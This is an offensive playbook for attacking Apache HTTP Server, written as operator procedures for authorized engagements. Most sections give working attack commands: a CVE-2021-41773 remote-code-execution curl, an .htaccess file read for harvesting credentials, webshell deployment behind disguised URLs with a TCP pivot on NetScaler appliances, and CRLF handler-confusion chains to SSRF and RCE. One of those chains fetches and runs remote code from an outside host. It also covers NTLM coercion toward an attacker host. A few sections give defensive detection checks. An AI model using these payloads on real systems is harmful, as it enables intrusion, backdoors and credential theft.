# Apache HTTP Server — Field Playbook

Operational procedures for assessing Apache front ends, module configs, rewrite logic, and handlers. Assumes an authorized engagement and an operator with shell access on a target host (white-box) or network position to reach the origin (black-box).

---

## Executable PHP extensions

**When to use:** You hold a shell on the box and need to know how PHP is wired in before testing handler confusion, disguised extensions, or source disclosure.

1. Enumerate enabled modules and handlers:

```
grep -R -B1 "httpd-php" /etc/apache2
```

2. Locate PHP handler configuration directly:

```
ls -l /etc/apache2/mods-available/php*.conf /etc/apache2/mods-enabled/php*.conf /etc/httpd/conf.d/php*.conf 2>/dev/null
```

3. Note the PHP version and SAPI from the active config; `php7.3.conf` vs `php8.2.conf` changes which directive set is available (`php_flag` vs `php_admin_flag`).

4. Cross-check the running process: `ps -ef | grep -E 'httpd|apache2'`, then `httpd -V | head -5` for compiled-in module list.

---

## Disguised PHP handlers and HTTP-to-TCP pivot (NetScaler-style appliances)

**When to use:** You have privileged code execution on an Apache-based appliance (Citrix NetScaler ADC/Gateway), the config directory is writable, and the web directory is writable. Goal: host a shell behind a benign-looking URL and pivot into the internal network.

**Preconditions:** write access to the appliance config (e.g. `/etc/httpd.conf`, `/nsconfig/httpd.conf`) **and** the web root (e.g. `/var/netscaler/gui/vpn/scripts/linux/`); ability to reload Apache.

1. Map the existing handler and alias landscape:

```
grep -Eni 'application/x-httpd-php|php_flag|Alias(Match)?|RewriteRule' /etc/httpd.conf /nsconfig/httpd.conf /flash/nsconfig/httpd.conf 2>/dev/null
```

2. Deploy the package-extension variant. Write the shell (e.g. `shell.php` content) into the web directory, then add:

```
php_flag engine on

Header set Cache-Control "no-cache"

AddHandler application/x-httpd-php .deb
```

3. Deploy the stealthier variant that separates public extension from stored file:

```
php_flag engine on
AliasMatch ^/vpn/media/(.+).ico$ /var/netscaler/gui/vpn/scripts/linux/$1.sig
AddHandler application/x-httpd-php .sig
```

4. Reload Apache and request the disguised URL. Expect status 404 with a multi-kilobyte body containing command output — status-code-only review will miss it:

```
curl -sk -i 'https://target/vpn/media/<name>.ico'
```

5. If the implant reads Base64 from PHP server variables (e.g. `HTTP_NSC_LDAP`, `HTTP_NSC_CLIENTTYPE`), send the payload in that header:

```
curl -sk -i -H 'HTTP_NSC_CLIENTTYPE: <base64 of command>' 'https://target/vpn/media/x.ico'
```

6. For arbitrary TCP pivoting without a new external listener, run a loopback daemon that writes its port to `/tmp/.uxdport` and holds an exclusive lock on `/tmp/.uxdlock`. The web-side PHP bridge concatenates numbered `HTTP_X_UX_[0-9]+` values (or a single `HTTP_X_UX` value), Base64-decodes them, and sends them to the ephemeral listener on `127.0.0.1`. The daemon accepts length-prefixed frames: 4-byte big-endian length followed by JSON. Supported actions:

| Action | Purpose |
|---|---|
| `open` | open outbound TCP session to a destination |
| `push` | write bytes to an open session |
| `pull` | read bytes from an open session |
| `exch` | write then read |
| `close` | tear down session |
| `ping` | liveness check |

7. Validate the whole chain rather than a single filename:

```
grep -rlE 'uxdport|uxdlock|HTTP_X_UX' /var/netscaler/gui /tmp /flash 2>/dev/null
ls -l /bin/sh /tmp/.uxdport* /tmp/.uxdlock 2>/dev/null
sockstat -4 -l 2>/dev/null
```

8. Treat SUID on `/bin/sh` as supporting context only — `nosuid`, `no_new_privs`, and inherited process restrictions can block the transition. Confirm execution conditions explicitly rather than assuming.

---

## High-value Apache handlers to enumerate

**When to use:** You want fast, low-noise recon of built-in endpoints before deep testing.

1. Sweep the standard handler endpoints:

```
for u in /server-status /server-status?auto /server-info /server-info?config /server-info?list /server-info?server /server-info?providers /balancer-manager; do
echo "### $u"
curl -sk -i "https://target$u" | sed -n '1,40p'
done
```

2. Mine `server-info?config` for pivot material:

```
curl -sk https://target/server-info?config | grep -E 'ProxyPass|ProxyPassMatch|SetHandler|AddHandler|AddType|ScriptAlias|ExecCGI|DAV On|AllowOverride'
```

3. Extract internal paths, admin URLs, and tokens from `server-status?auto` request lines:

```
curl -sk 'https://target/server-status?auto' | grep -oE '(https?://[^ ]+|/(admin|internal|manage)[^ ]*)' | sort -u
```

4. Interpret findings:

| Endpoint | Discloses | Action if writable |
|---|---|---|
| `/server-status` (`ExtendedStatus On`) | live requests, client IPs, vhosts, worker state, internal paths | — |
| `/server-info` | parsed config: DocumentRoot, ProxyPass, ScriptAlias, SetHandler, auth rules, backend hosts | — |
| `/balancer-manager` | BalancerMember backends, routes, stickysession names, worker state | disable backends, change weights |

5. Caveat: `server-info` does not list `.htaccess` directives. Absence there does not prove a directory is clean. If you can write `.htaccess` and `AllowOverride FileInfo` is set, `SetHandler` in `.htaccess` re-opens `mod_status`/`mod_info`.

---

## Malicious Apache modules: trusted-origin proxying and response injection

**When to use:** You have root on the box and suspect a DSO implant that proxies selected URI prefixes to an external upstream, injects content into responses, or strips CSP. Filenames and mtimes are unreliable trust signals.

**Preconditions:** `apxs`/`apxs` variants, headers module, and a writable module directory.

1. Dump the runtime module set (static + dynamic):

```
apachectl -M 2>/dev/null || apache2ctl -M 2>/dev/null || httpd -M 2>/dev/null
```

2. Correlate `LoadModule` entries with binaries, ownership, hashes, and metadata:

```
grep -RInE '^[[:space:]]*LoadModule' /etc/apache2 /etc/httpd /usr/local/apache2/conf 2>/dev/null
find -L /usr/lib/apache2/modules /usr/lib64/httpd/modules /etc/httpd/modules /usr/local/apache2/modules -type f -name '*.so' -print0 2>/dev/null |
while IFS= read -r -d '' so; do
stat -c '%n | mode=%a uid=%u gid=%g | mtime=%y | ctime=%z' "$so"
sha256sum "$so"
dpkg-query -S "$so" 2>/dev/null || rpm -qf "$so" 2>/dev/null || echo "UNOWNED: $so"
done
```

3. Verify package integrity:

```
rpm -V httpd 2>/dev/null
dpkg --verify apache2 2>/dev/null
```

4. Inspect suspicious DSOs for embedded upstreams, HTTP clients, encrypted rule blobs, and injection placeholders:

```
readelf -d /path/to/module.so | grep -E 'NEEDED|curl|ssl|crypto'
strings -a /path/to/module.so | grep -Ei 'https?://|libcurl|RC4|proxy:|content-security-policy|\{host\}|\{url\}'
```

5. Confirm the implant was built with the legitimate toolchain (`apxs -i -a -c module.c` installs the DSO into the module dir and appends `LoadModule`):

```
ls -lt /usr/lib/apache2/modules/*.so /usr/lib64/httpd/modules/*.so 2>/dev/null | head -20
```

6. Detect conditional cloaking by fetching the same URL with different identities and comparing status, headers, length, and hashes:

```
url='https://target/suspected-path'
curl -skD browser.h -o browser.b -A 'Mozilla/5.0' -e 'https://target/' "$url"
curl -skD crawler.h -o crawler.b -A 'Googlebot/2.1 (+http://www.google.com/bot.html)' "$url"
sha256sum browser.b crawler.b
wc -c browser.b crawler.b
diff -u browser.h crawler.h
diff -u browser.b crawler.b
```

7. Flag as a finding when differences in CSP, injected markup, or upstream-themed content cannot be explained by ordinary personalization — and note that a stripped/replaced CSP header is server-side policy removal, not a browser parsing bypass.

---

## CVE-2021-41773 — path traversal / RCE

**When to use:** Target runs Apache httpd 2.4.49 or 2.4.50 (and 2.4.51 only if `mod_cgi`/`mod_cgid` are not fully disabled). Patched in 2.4.51.

1. Probe for traversal with a CGI path:

```
curl http://172.18.0.15/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh --data 'echo Content-Type: text/plain; echo; id; uname'
```

2. Expected evidence of exploitation: `uid=1(daemon) gid=1(daemon) groups=1(daemon)` and `Linux` in the response body.

3. If `Require all granted` is not present, retry with `POST` variants and additional traversal depths; on 2.4.50 the vulnerability also applies to CGI scripts by default.

4. Stop testing — do not brute-force — on 2.4.51+ unless the server was built from a vulnerable tree; confirm version with `curl -skI` banner or `httpd -v`.

---

## LFI via .htaccess ErrorDocument (ap_expr `file()`)

**When to use:** You can control a directory's `.htaccess` and the vhost/dir allows `AllowOverride FileInfo` (or `All`). You want to read files readable by the Apache worker user.

**Preconditions:** Apache 2.4 with the expression parser (default in 2.4); `AllowOverride FileInfo` (or `All`) on that path; Apache user (typically `www-data`/`apache`) has read permission on the target file.

1. Write the `.htaccess` payload:

```
# Optional marker header just to identify your tenant/request path
Header always set X-Debug-Tenant "demo"
# On any 404 under this directory, return the contents of an absolute filesystem path
ErrorDocument 404 %{file:/etc/passwd}
```

2. Trigger it by requesting a non-existent path beneath that directory (userdir-style hosting example):

```
curl -s http://target/~user/does-not-exist | sed -n '1,20p'
```

3. Only absolute paths work; content is returned as the 404 response body. Effective permissions are the Apache user's — `/root/*` and `/etc/shadow` are normally unreadable.

4. If the original `.htaccess` is root-owned but the parent directory is tenant-writable and permits rename, swap it out over SFTP/FTP:

```
rename .htaccess .htaccess.bk
```

5. Use reads to harvest DB credentials, API keys, and application source under DocumentRoot or vhost config paths.

---

## Confusion attack — filename truncation

**When to use:** The target has `mod_rewrite` rules that interpolate attacker input into a filesystem path, or that force the `application/x-httpd-php` handler based on the request path.

**Preconditions:** rewrite rules that capture user input and substitute it into a target path/handler; PHP-FPM or mod_php handling `.php`.

1. Detect path truncation: `mod_rewrite` trims `r->filename` after a `?` character. Given:

```
RewriteEngine On
RewriteRule "^/user/(.+)$" "/var/user/$1/profile.yml"
```

2. Request the expected path, then the truncated form:

```
curl http://server/user/orange
curl http://server/user/orange%2Fsecret.yml%3F
```

The second returns `/var/user/orange/secret.yml` instead of `/var/user/orange/profile.yml`.

3. Detect handler misassignment. Given:

```
RewriteEngine On
RewriteRule ^(.+\.php)$ $1 [H=application/x-httpd-php]
```

4. Upload an image containing PHP code (e.g. `1.gif` starting with `GIF89a` plus `<?php ... ?>`), then request it with a `.php` suffix after the `?`:

```
curl http://server/upload/1.gif
curl http://server/upload/1.gif%3fooo.php
```

Evidence of execution: the body returns the image magic followed by the command output, e.g. `GIF89a uid=33(www-data) gid=33(www-data) groups=33(www-data)`.

5. Detect ACL bypass via PHP-FPM URL handling. Given:

```
AuthType Basic
AuthName "Admin Panel"
AuthUserFile "/etc/apache2/.htpasswd"
Require valid-user
```

6. Bypass by appending `.php` after an encoded `?`, since PHP-FPM strips everything after `?` but Apache's auth check applies to the original path:

```
curl http://server/admin.php%3Fooo.php
```

---

## Confusion attack — DocumentRoot confusion

**When to use:** The config has rewrites relative to `DocumentRoot` that let Apache probe paths outside the document root.

1. Identify the pattern:

```
DocumentRoot /var/www/html
RewriteRule ^/html/(.*)$ /$1.html
```

2. Test whether the path resolves against both DocumentRoot and filesystem root:

```
curl -sk https://server/abouth.html
```

The request may check `/var/www/html/about.html` **and** `/about.html`, creating a filesystem-access primitive where other authorization conditions permit.

3. CGI source disclosure via a trailing encoded `?`:

```
curl http://server/cgi-bin/download.cgi
curl http://server/html/usr/lib/cgi-bin/download.cgi%3F
```

The second returns the script source (`#!/usr/bin/perl`, `use CGI;`, …).

4. PHP source disclosure across vhosts, using a static vhost to reach another vhost's DocumentRoot:

```
curl http://www.local/var/www.local/config.php%3F -H "Host: static.local"
```

---

## Confusion attack — local gadgets in `/usr/share`

**When to use:** You already have a file-read or handler-confusion primitive and need to escalate it to RCE, SSRF, or XRF using files installed by the OS or by packages.

**Preconditions:** a working read primitive (LFI, traversal, `server-info` disclosure) and a permissive `Require all granted` for `/usr/share` (Debian/Ubuntu default).

1. Confirm `/usr/share` is web-reachable and granted:

```
curl -sk -o /dev/null -w '%{http_code}\n' http://server/usr/share/
```

2. Test these gadget classes:

| Class | Path | Effect |
|---|---|---|
| Env disclosure | `/usr/share/doc/websocketd/examples/php/dump-env.php` | leaks environment variables |
| Web app info | `/usr/share/nginx/html/`, `/usr/share/jetty9/etc/`, `/usr/share/jetty9/webapps/` | leaks `web.xml`, app metadata |
| LFI | `/usr/share/doc/libphp-jpgraph-examples/examples/show-source.php`, `/usr/share/javascript/jquery-jfeed/proxy.php`, `/usr/share/moodle/mod/assignment/type/wims/getcsv.php` | reads `/etc/passwd` and other files |
| SSRF | `/usr/share/php/magpierss/scripts/magpie_debug.php` | arbitrary URL fetch |
| RCE | outdated PHPUnit (`/usr/share/phpunit/…`), `phpliteadmin` (`/usr/share/phpliteadmin/…`) | code execution when source-read or handler confusion is available |

3. Escalate with symlinks left by installed software:

| Source | Link target |
|---|---|
| `/usr/share/cacti/site/` | `/var/log/cacti/` |
| `/usr/share/solr/data/` | `/var/lib/solr/data` |
| `/usr/share/solr/conf/` | `/etc/solr/conf/` |
| `/usr/share/mediawiki/config/` | `/var/lib/mediawiki/config/` |
| `/usr/share/simplesamlphp/config/` | `/etc/simplesamlphp/` |

4. Enumerate real symlinks under `/usr/share` to catch site-specific gadgets:

```
find -L /usr/share -maxdepth 4 -type l -printf '%p -> %l\n' 2>/dev/null | head -50
```

---

## Confusion attack — handler confusion (AddType / AddHandler)

**When to use:** You can influence the response `Content-Type` or trigger an internal re-dispatch of a request. `AddType` and `AddHandler` both enable PHP processing; Apache copies `r->content_type` into `r->handler` when the handler is empty, making the directives interchangeable in practice.

**Preconditions for the arbitrary-handler chain:** a CGI script (or another response source) that reflects attacker input into response headers, giving CRLF injection into `Location`/`Content-Type`, or an SSRF primitive with full control of response headers.

1. Confirm the mapping overlap in config:

```
grep -RInE 'AddType|AddHandler|SetHandler' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

2. Trigger a local redirect that restarts request processing with a `Content-Type` naming a module handler. The CGI script returns a `local-pathquery` `Location` (RFC 3875 §6.2.2) plus a `Content-Type` handler name:

```
http://server/cgi-bin/redir.cgi?r=http://%0d%0a
Location:/ooo %0d%0a
Content-Type:server-status %0d%0a
%0d%0a
```

3. Reach a locally-restricted handler — with `SetHandler server-status` / `Require local` in place, the redirect reaches it from remote.

4. Escalate to full SSRF via `mod_proxy`:

```
http://server/cgi-bin/redir.cgi?r=http://%0d%0a
Location:/ooo %0d%0a
Content-Type:proxy:
http://example.com/%3F
%0d%0a
%0d%0a
```

Note: `X-Forwarded-For` is added, which blocks cloud metadata endpoints — use an internal pivot instead.

5. Reach PHP-FPM's Unix socket to execute a backdoor in `/tmp/`:

```
http://server/cgi-bin/redir.cgi?r=http://%0d%0a
Location:/ooo %0d%0a
Content-Type:proxy:unix:/run/php/php-fpm.sock|fcgi://127.0.0.1/tmp/ooo.php %0d%0a
%0d%0a
```

6. Escalate to RCE using `pearcmd.php` from the official PHP Docker image:

```
http://server/cgi-bin/redir.cgi?r=http://%0d%0a
Location:/ooo? %2b run-tests %2b -ui %2b $(curl${IFS}
orange.tw/x|perl
) %2b alltests.php %0d%0a
Content-Type:proxy:unix:/run/php/php-fpm.sock|fcgi://127.0.0.1/usr/local/lib/php/pearcmd.php %0d%0a
%0d%0a
```

7. Also test PHP source disclosure via handler confusion: an incorrect client `Content-Length` interacting with ModSecurity error handling can overwrite `r->content_type` with `text/html` and cause Apache to return PHP source. Consult current Apache advisories before relying on version-specific behavior — the original research was marked undisclosed.

---

## Reverse-proxy request splitting via RewriteRule `[P]` / ProxyPassMatch

**When to use:** Apache 2.4.56+ (bug fixed in 2.4.56 — earlier versions affected) and the config re-inserts attacker-controlled captures (`$1`, `$2`) into the proxied request-target.

1. Audit for the pattern:

```
grep -RInE 'RewriteRule.*\[.*P.*\]|ProxyPassMatch|SetHandler\s+"proxy:|SetHandler\s+proxy:' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

2. Fuzz the attacker-controlled capture with: `%0d%0a`; encoded `?`, `#`, `;`; duplicated slashes and dot segments; path or query fragments that alter the upstream route.

3. Continue with HTTP request smuggling testing on any hit.

---

## `UnsafeAllow3F` and `UnsafePrefixStat`

**When to use:** Apache 2.4.60+ and the config opts back into pre-2024 dangerous rewrite behavior.

**Preconditions:** `UnsafeAllow3F` — rewrites continue when the request contains encoded `?` (`%3f`) and the substitution also contains a literal `?`. `UnsafePrefixStat` — server-scoped substitutions starting with a backreference or variable resolve to a filesystem path without a safe DocumentRoot prefix first.

1. Audit:

```
grep -RInE 'UnsafeAllow3F|UnsafePrefixStat|RewriteRule' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

2. Re-test `%3f` in attacker-controlled captures that feed `RewriteRule` substitutions or handler selection.

3. Re-test server/vhost-scoped rewrites whose first path segment comes from `$1`, `%{ENV:*}`, `%{HTTP:*}`, or similar attacker-influenced variables — expect path escapes and unexpected local file resolution.

---

## Windows UNC path / NTLM coercion

**When to use:** Windows Apache deployments where untrusted input reaches `mod_rewrite`, `ap_expr`, or type-map resolution.

**Preconditions:** `AllowEncodedSlashes On` (plus `MergeSlashes Off` on 2.4.65 and earlier is the sharpest case); or an upload path with type-map support enabled.

1. Probe:

```
curl http://server/%5C%5Cattacker-server/path/to
```

2. If the server is Windows-based and accepts the request, expect an outbound SMB authentication attempt to the attacker host. Treat the captured hash as relay material for NTLM relay.

3. With file upload plus type-map support, upload a `.var` file whose URI points to a UNC path to trigger the same outbound authentication.

---

## Request-controlled Content-Type + mod_headers

**When to use:** `mod_proxy` is loaded and `mod_headers` copies attacker-controlled data into the request or response `Content-Type`.

**Preconditions:** Apache 2.4.64 fixed this class — check the version before claiming the finding.

1. Audit:

```
grep -RInE '(RequestHeader|Header).*(Content-Type|Content-type)' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

2. If `Content-Type` is request-influenced, test handler values exactly as in the CRLF chain: `proxy:http://...`, `proxy:unix:/...|fcgi://...`, and local handler names.

---

## Apache 2.4.64 `RewriteCond expr` bug

**When to use:** Fingerprint shows exactly Apache 2.4.64. Every `RewriteCond expr ...` test evaluates to true.

1. Audit:

```
grep -RIn 'RewriteCond expr' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

2. Re-test every gate built on it: IP allowlists, header checks, path canonicalization, negative conditions, and "proxy only if…" logic. All pass unexpectedly.

---

## `AddType` handler mapping regressions

**When to use:** Config uses legacy `AddType application/x-httpd-php .php` style mappings. 2.4.60 and 2.4.61 had regressions disclosing PHP source; 2.4.62 fixed it, but legacy mappings remain common.

1. Audit:

```
grep -RInE 'AddType\s+application/x-httpd-php|AddType\s+.*x-httpd' /etc/apache2 /usr/local/apache2/conf 2>/dev/null
```

2. Compare a direct request against any indirect path that reaches the same script through an internal rewrite, local redirect, or `ErrorDocument` chain.

3. Report only when the body is served as `text/plain`/`text/html` source rather than executed.

---

## Absolute `UserDir` and single-dot equivalence

**When to use:** `mod_userdir` uses an absolute, non-wildcard `UserDir` (e.g. `UserDir /var/html`, mapping `/~user/` beneath it). Disclosed on 2.4.0–2.4.68; fixed in 2.4.69.

1. Compare the plain and `/./`-bearing forms, preserving the dot segment:

```
curl -i --path-as-is 'https://target.example/~user/restricted.txt'
curl -i --path-as-is 'https://target.example/~user/./restricted.txt'
```

2. Confirm the resource should be inaccessible, then confirm the returned content differs. A status change alone does not prove disclosure.

3. Locate the directive:

```
grep -RInE '^\s*UserDir' /etc/apache2 /etc/httpd /usr/local/apache2/conf 2>/dev/null
```
